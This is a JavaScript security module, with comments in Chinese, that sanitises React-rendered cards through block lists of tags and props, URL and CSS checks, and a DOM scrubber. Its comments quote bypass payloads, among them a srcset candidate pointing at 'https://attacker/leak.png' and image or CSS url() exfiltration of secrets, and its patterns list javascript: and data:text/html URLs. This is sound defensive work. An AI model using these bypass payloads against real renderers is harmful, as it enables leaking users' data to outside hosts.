// TCK 元素闸（运行时，浏览器宿主 + 服务端闸门共用一份禁表；纯函数、无依赖）。
// 背景（DSH 审计 🔴，cc 2026-12-06）：静态闸门只认非计算的字面量属性名，`{["dangerouslySetInnerHTML"]: …}`、
// `{...obj}`（obj 由 JSON.parse / Object.fromEntries 运行时拼出）都能把 HTML 塞进 React；页面 CSP 又必须带
// 'unsafe-inline'（页面自身内联脚本），<img onerror> 照样执行——"闸门两头落空"。
// 三道闸（任一道单独都不够，叠起来才闭合）：
//   ① 静态：计算字面量键、成员名、敏感字符串一并按禁表拒（gate.mjs）；
//   ② 元素工厂：卡片拿到的 react / react/jsx-runtime 是包过的——jsx/jsxs/createElement/cloneElement 收到禁用属性
//      或禁用标签直接抛错（渲染失败 = fail-closed，宿主走旧卡降级路径），不管 props 是字面量、展开还是运行时拼的；
//   ③ DOM 降级路径：卡片 Shadow 根挂 MutationObserver，凡出现 on* 事件属性 / javascript: 链接 / 禁用标签立即清掉
//      ——防伪造 React 元素对象（绕开工厂）这条最后的路；React 自己从不写 on* 属性（事件走委托），正常卡零影响。
export const FORBIDDEN_TAGS = Object.freeze(['script', 'iframe', 'object', 'embed', 'form', 'a', 'link', 'meta', 'base', 'style',
  'frame', 'frameset', 'portal',
  // SVG 动画可在渲染后把 href 改成外链（<set attributeName="href" to="https://…">），绕开属性检查（cc 2026-12-06 S01）
  'set', 'animate', 'animatemotion', 'mpath']);
// ref 只在静态层禁（卡片源码不许写）：lucide 图标内部经 forwardRef 合法地传 ref，运行时不拦。
export const FORBIDDEN_PROPS = Object.freeze(['dangerouslySetInnerHTML', 'ref', 'srcDoc', 'formAction']);
export const RUNTIME_FORBIDDEN_PROPS = Object.freeze(['dangerouslySetInnerHTML', 'srcDoc', 'srcdoc', 'formAction']);
// HTML 注入载荷键与 React 元素标记：卡片不需要，出现即拒（静态 + 运行时键闸）
export const FORBIDDEN_PAYLOAD_KEYS = Object.freeze(['__html', '$$typeof']);

const TAGS = new Set(FORBIDDEN_TAGS);
const PROPS = new Set(RUNTIME_FORBIDDEN_PROPS);

// ── S01/S04 外发闸（cc 2026-12-06）：卡片不许让浏览器去请求任何外部地址 ──────────────────────────
// 背景：fetch/XHR 已在静态层禁掉，但 <img src="https://x/?d=秘密">、style={{backgroundImage:'url(https://…)'}}、
// <video poster>、Tailwind 任意值 bg-[url(https://…)] 都是"渲染即外发"——卡片读到的记忆/任务素材可被带出去。
// 页面级 CSP 不能收紧 img-src（信息流要显示外站新闻配图），所以在元素层收口：URL 类属性与样式里的 url()
// 只许 #片段 与 data:image/*（本地、不发请求）；其余一律拒（渲染失败 = fail-closed，走旧卡降级路径）。
export const URL_PROPS = Object.freeze(['src', 'srcset', 'imagesrcset', 'poster', 'href', 'xlinkhref', 'xlink:href', 'action',
  'formaction', 'data', 'background', 'ping', 'cite', 'longdesc', 'lowsrc', 'dynsrc', 'codebase', 'manifest', 'profile',
  'archive', 'classid', 'usemap', 'icon']);
const URL_SET = new Set(URL_PROPS);
const SAFE_URL = /^\s*(?:#|data:image\/(?:png|jpe?g|gif|webp|avif|bmp|svg\+xml)[;,])/i;
// srcset / imagesrcset 是「多候选 URL」属性（N-01 同轮，DSH xv6 2026-12-07 核出的 srcSet 残口）：
// 只把整个字符串当前缀查会被 `data:image/png;base64,AAAA 1x, https://attacker/leak.png 2x` 绕过——
// 首候选是安全 data:image，后一个外链候选照样被浏览器按 DPR 拉取。这里按空白切候选：
// 描述符（1x / 100w）放行，其余每个 token 一律当 URL 用同一 SAFE_URL 校验（相对地址 /api/x 也是一次请求，拒）。
// 逗号分隔符可能贴在 token 尾部（"1x," / "data:...,"），先剥尾逗号；data: URL 内的逗号在 token 内部，不剥中间。
const SRCSET_PROPS = new Set(['srcset', 'imagesrcset']);
const SRCSET_DESCRIPTOR = /^\d+(?:\.\d+)?[wx]$/;
/** srcset 值里是否含任何可外发候选。true = 拒（渲染失败，宿主走旧卡降级路径）。 */
export function unsafeSrcset(text) {
  for (const raw of String(text).split(/[\t\n\f\r ]+/)) {
    if (!raw) continue;
    const token = raw.replace(/,+$/, '');
    if (!token) continue; // 纯逗号：候选分隔符
    if (SRCSET_DESCRIPTOR.test(token)) continue; // 1x / 2.5x / 100w
    if (!SAFE_URL.test(token)) return true;
  }
  return false;
}
/** 解 CSS 转义（\75 rl( / u\rl( 也是 url()），再查。 */
export function decodeCssEscapes(text) {
  return String(text).replace(/\\([0-9a-f]{1,6})[ \t\n]?/gi, (_, h) => { const c = parseInt(h, 16); return c > 0 && c <= 0x10ffff ? String.fromCodePoint(c) : ''; })
    .replace(/\\([\s\S])/g, '$1');
}
/** 样式文本会不会让浏览器外发：@import / image-set / 旧 IE 表达式，或任何非 #/data:image 的 url()。 */
export function unsafeCss(text) {
  const s = decodeCssEscapes(text).replace(/\/\*[\s\S]*?\*\//g, '');
  if (/@import|image-set\s*\(|expression\s*\(|-moz-binding|behavior\s*:|src\s*\(/i.test(s)) return true;
  for (const m of s.matchAll(/url\s*\(\s*(['"]?)([^'")]*)/gi)) if (!SAFE_URL.test(m[2])) return true;
  return false;
}
/** 单个属性值是否外发：URL 类属性只许安全 URL；任何字符串值里出现 url( 一并按样式查（SVG fill="url(https://…)"）。 */
// hostOnly=false：组件元素（<Action action="chat.composer.fill">）的 URL 名属性是组件自己的参数，不是 DOM 属性，只查样式。
export function unsafeValue(key, value, { host = true } = {}) {
  const k = String(key).toLowerCase();
  // S-1（DSH 审核）：非字符串值会被 React 字符串化后落进 DOM——new String(url)、[url]、{toString(){…}} 都能绕开字符串检查。
  // 宿主元素上，除 children/style/事件回调/ref 外，属性值只许原始类型；样式值同理只许 string/number。
  if (host && value !== null && (typeof value === 'object' || typeof value === 'symbol') && k !== 'children' && k !== 'style') return true;
  if (host && typeof value === 'function' && !/^on/.test(k)) return true;
  if (typeof value === 'string') {
    if (host && SRCSET_PROPS.has(k)) { if (unsafeSrcset(value)) return true; }
    else if (host && URL_SET.has(k) && value.trim() && !SAFE_URL.test(value)) return true;
    if (/url|image-set|@import|\\/i.test(value) && /\(|@/.test(value) && unsafeCss(value)) return true;
  }
  if (k === 'style' && value && typeof value === 'object') {
    if (Object.getPrototypeOf(value) !== Object.prototype && Object.getPrototypeOf(value) !== null) return true;
    for (const v of Object.values(value)) {
      if (v !== null && v !== undefined && typeof v !== 'string' && typeof v !== 'number' && typeof v !== 'boolean') return true;
      if (typeof v === 'string' && unsafeCss(v)) return true;
    }
  }
  return false;
}

function blocked(what) {
  return Object.assign(new TypeError('tck: blocked ' + what), { code: 'tck.element' });
}

export function checkElement(type, props) {
  if (typeof type === 'string' && TAGS.has(type.toLowerCase())) throw blocked('tag <' + type + '>');
  if (props && typeof props === 'object') {
    // 原型上挂属性（jsx('img', {__proto__: {src}})：React 用 for-in 会读到继承属性）→ 只认普通对象（S02）
    const proto = Object.getPrototypeOf(props);
    if (proto !== Object.prototype && proto !== null) throw blocked('props prototype');
    for (const k of Reflect.ownKeys(props)) {
      if (typeof k !== 'string') continue;
      if (PROPS.has(k) || FORBIDDEN_PAYLOAD_KEYS.includes(k)) throw blocked('prop ' + k);
      if (unsafeValue(k, props[k], { host: typeof type === 'string' })) throw blocked('external url in ' + k);
      // 字符串型事件属性（onerror="…"）：React 本身会忽略，这里再拦一次，宁严勿漏
      if (typeof type === 'string' && /^on/i.test(k) && typeof props[k] === 'string') throw blocked('prop ' + k);
    }
  }
}

const wrap = (fn, typeAt, propsAt) => (typeof fn !== 'function' ? fn : function guarded(...args) {
  const type = typeAt === 'element' ? (args[0] && args[0].type) : args[typeAt];
  checkElement(type, args[propsAt]);
  return fn.apply(this, args);
});

// ── S02/S03 渲染树闸（cc 2026-12-06）：工厂闸只管"调用"，管不住三条路 ──────────────────────────
//   ① 伪造元素：{...(<i/>), type:'img', props:{src}} 展开就带上 $$typeof，根本不过 jsx()；
//   ② 事后改：const e = <img/>; e.props.src = 外链（生产版 React 元素不冻结）；
//   ③ ref 逃逸：ref 回调拿到真实 DOM 节点 → ownerDocument / attachShadow 绕开 MutationObserver。
// 做法：卡片里每个组件的"渲染产物"在交给 React 之前整棵过一遍——逐个元素只读一次 type/key/props（防 getter 两面派），
// 只拷自有属性（丢掉 __proto__ 继承的），按元素闸检查后用真 jsx 重建；非空 ref 一律拒；子组件类型换成同样过闸的包装
// （WeakMap 缓存，身份稳定不重挂载）。只放行可信类型：宿主运行时导出、本闸包装过的 memo/forwardRef/context、React 内置符号。
export function createRenderGuard(rt, { trusted = [] } = {}) {
  const ELEMENT = rt.jsx('i', {}).$$typeof;
  const trust = new WeakSet();
  const addTrusted = (v) => { if (v && (typeof v === 'object' || typeof v === 'function')) trust.add(v); return v; };
  for (const v of trusted) addTrusted(v);
  const wrapped = new WeakMap();
  let sanitize;
  const guardType = (type) => {
    if (typeof type === 'string' || typeof type === 'symbol') return type;
    if ((typeof type === 'function' || (type && typeof type === 'object')) && trust.has(type)) return type;
    if (typeof type === 'function') {
      let w = wrapped.get(type);
      if (w) return w;
      if (type.prototype && type.prototype.isReactComponent) {
        w = class extends type { render() { return sanitize(super.render()); } };
      } else {
        w = function TckGuarded(props) { return sanitize(type(props)); };
      }
      try { Object.defineProperty(w, 'name', { value: type.name || 'Card' }); } catch {}
      wrapped.set(type, w); trust.add(w);
      return w;
    }
    throw blocked('component type');
  };
  const isEl = (v) => !!v && typeof v === 'object' && v.$$typeof === ELEMENT;
  const elemsIn = (v, depth) => (isEl(v) ? sanitize(v, depth) : Array.isArray(v) && v.some((x) => isEl(x) || Array.isArray(x)) ? v.map((x) => elemsIn(x, depth + 1)) : v);
  const rebuild = (el, depth) => {
    const rawType = el.type; const rawKey = el.key; const rawRef = el.ref; const src = el.props;
    const type = guardType(rawType);
    if (src != null && typeof src !== 'object') throw blocked('props');
    const props = {};
    for (const k of src ? Object.keys(src) : []) props[k] = src[k];
    if ((rawRef != null) || props.ref != null) throw blocked('prop ref');
    delete props.ref;
    if (props.style && typeof props.style === 'object') props.style = Object.freeze({ ...props.style });
    checkElement(type, props);
    for (const k of Object.keys(props)) props[k] = k === 'children' ? sanitize(props[k], depth + 1) : elemsIn(props[k], depth + 1);
    return rawKey == null ? rt.jsx(type, props) : rt.jsx(type, props, String(rawKey));
  };
  sanitize = (node, depth = 0) => {
    if (depth > 256) throw blocked('tree depth');
    if (node == null || typeof node === 'boolean' || typeof node === 'string' || typeof node === 'number' || typeof node === 'bigint') return node;
    if (Array.isArray(node)) return node.map((c) => sanitize(c, depth + 1));
    if (isEl(node)) return rebuild(node, depth);
    // 门户 / lazy / thenable / 迭代器 / 普通对象：卡片用不到，一律拒
    throw blocked('child');
  };
  return { guardType, sanitize, addTrusted, isTrusted: (v) => trust.has(v) };
}

/** 卡片看到的 react：createElement / cloneElement 过闸；有渲染树闸时 memo/forwardRef/createContext 产物登记可信、lazy 禁用。 */
export function guardReact(React, renderGuard = null) {
  const out = { ...React };
  out.createElement = wrap(React.createElement, 0, 1);
  out.cloneElement = wrap(React.cloneElement, 'element', 1);
  if (renderGuard) {
    const g = renderGuard;
    out.memo = (type, cmp) => g.addTrusted(React.memo(g.guardType(type), cmp));
    out.forwardRef = (render) => g.addTrusted(React.forwardRef(function TckForward(p, ref) { return g.sanitize(render(p, ref)); }));
    out.createContext = (v) => { const c = React.createContext(v); g.addTrusted(c); g.addTrusted(c.Provider); return c; };
    out.lazy = () => { throw blocked('lazy'); };
  }
  out.default = out;
  return Object.freeze(out);
}

/** 卡片看到的 react/jsx-runtime：jsx / jsxs / jsxDEV 过闸。 */
export function guardJsxRuntime(rt) {
  const out = { ...rt };
  for (const k of ['jsx', 'jsxs', 'jsxDEV']) if (typeof rt[k] === 'function') out[k] = wrap(rt[k], 0, 1);
  out.default = out;
  return Object.freeze(out);
}

const BAD_URL = /^\s*(?:javascript|vbscript|data\s*:\s*text\/html)/i;
const URL_ATTRS = ['href', 'src', 'xlink:href', 'action', 'formaction', 'srcdoc', 'data'];

/** 清理一个节点子树：去 on* 属性 / 危险 URL / 禁用标签。返回清掉的条数（测试与上报用）。 */
export function scrubNode(node) {
  let n = 0;
  const visit = (el) => {
    if (!el || el.nodeType !== 1) return;
    const tag = String(el.localName || el.tagName || '').toLowerCase();
    if (TAGS.has(tag)) { el.remove(); n++; return; }
    for (const a of Array.from(el.attributes || [])) {
      const name = a.name.toLowerCase();
      if (name.startsWith('on') || (URL_ATTRS.includes(name) && BAD_URL.test(a.value)) ||
        (name === 'style' ? unsafeCss(a.value) : unsafeValue(name, a.value))) { el.removeAttribute(a.name); n++; }
    }
    for (const c of Array.from(el.children || [])) visit(c);
  };
  visit(node);
  return n;
}

/** 在卡片 Shadow 根上挂 DOM 降级路径；onHit(count) 用于上报。返回 disconnect。 */
export function watchShadow(root, onHit) {
  if (typeof MutationObserver !== 'function') return () => {};
  const mo = new MutationObserver((records) => {
    let n = 0;
    for (const r of records) {
      if (r.type === 'attributes') n += scrubNode(r.target);
      else for (const node of r.addedNodes) n += scrubNode(node);
    }
    if (n && onHit) { try { onHit(n); } catch {} }
  });
  mo.observe(root, { subtree: true, childList: true, attributes: true });
  return () => mo.disconnect();
}
